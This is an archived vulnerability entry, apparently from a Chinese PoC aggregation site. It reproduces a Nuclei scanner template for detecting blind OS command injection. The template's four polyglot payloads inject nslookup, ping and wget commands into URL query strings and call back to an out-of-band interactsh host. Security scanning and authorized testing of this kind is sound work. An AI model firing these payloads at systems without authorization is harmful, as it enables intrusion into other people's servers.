---
title: 'cmdi-blind-oast-polyglot: Blind OS Command Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cmdi-blind-oast-polyglot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/blind-oast-polyglots.yaml
biupoc_url: https://poc.biu.life/ti/jMs60qpr1YVtYVDAPDO70T7IsM2pt5FBXuOVAgms_n8kWZ-084RnNsR-5zwOlZADlU8FA6Mcsq1p0DIsNjSlShdbpkJRyn5t
references:
- https://github.com/Saitle/Yamilicious/blob/main/cmdi-blind-oast-polyglot.yaml
- https://github.com/Saitle/Yamilicious
- https://github.com/projectdiscovery/nuclei-templates/discussions/11743
---

# cmdi-blind-oast-polyglot: Blind OS Command Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jMs60qpr1YVtYVDAPDO70T7IsM2pt5FBXuOVAgms_n8kWZ-084RnNsR-5zwOlZADlU8FA6Mcsq1p0DIsNjSlShdbpkJRyn5t) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cmdi-blind-oast-polyglot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Potential blind OS command injection vulnerabilities, where the application constructs OS commands using unsanitized user input.Successful exploitation could lead to arbitrary command execution on the system.

## PoC

```yaml
id: cmdi-blind-oast-polyglot

info:
  name: Blind OS Command Injection
  author: pdteam,geeknik
  severity: high
  description: |
    Potential blind OS command injection vulnerabilities, where the application constructs OS commands using unsanitized user input.
    Successful exploitation could lead to arbitrary command execution on the system.
  reference:
    - https://portswigger.net/research/hunting-asynchronous-vulnerabilities
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md
  metadata:
    max-request: 4
  tags: cmdi,oast,dast,blind,polyglot,vuln

variables:
  marker: "{{interactsh-url}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      payload:
        - "&nslookup {{marker}}&'\\\"`0&nslookup {{marker}}&`'"
        - "1;nslookup${IFS}{{marker}};#${IFS}';nslookup${IFS}{{marker}};#${IFS}\";nslookup${IFS}{{marker}};#${IFS}"
        - "/*$(nslookup {{marker}})`nslookup {{marker}}``*/-nslookup({{marker}})-'/*$(nslookup {{marker}})`nslookup {{marker}}` #*/-nslookup({{marker}})||'\"||nslookup({{marker}})||\"/*`*/"
        - "$(ping -c 1 {{marker}} | nslookup {{marker}} ; wget {{marker}} -O /dev/null)"

    fuzzing:
      - part: query
        type: postfix
        fuzz:
          - "{{payload}}"

    stop-at-first-match: true
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 4a0a0047304502206a444a9acece7bd019548b1e08201a3550774099ab082c9b85ac7cf6d282a49e022100c15790c0d52b54c520db587da6e7aa8f3c21c0008bfc189ca3f51e11557b73e8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cmdi-blind-oast-polyglot-blind-os-command-injection.yaml`](../../pocs/2025/2025_cmdi-blind-oast-polyglot-blind-os-command-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/blind-oast-polyglots.yaml
- https://github.com/Saitle/Yamilicious/blob/main/cmdi-blind-oast-polyglot.yaml
- https://github.com/Saitle/Yamilicious
- https://github.com/projectdiscovery/nuclei-templates/discussions/11743
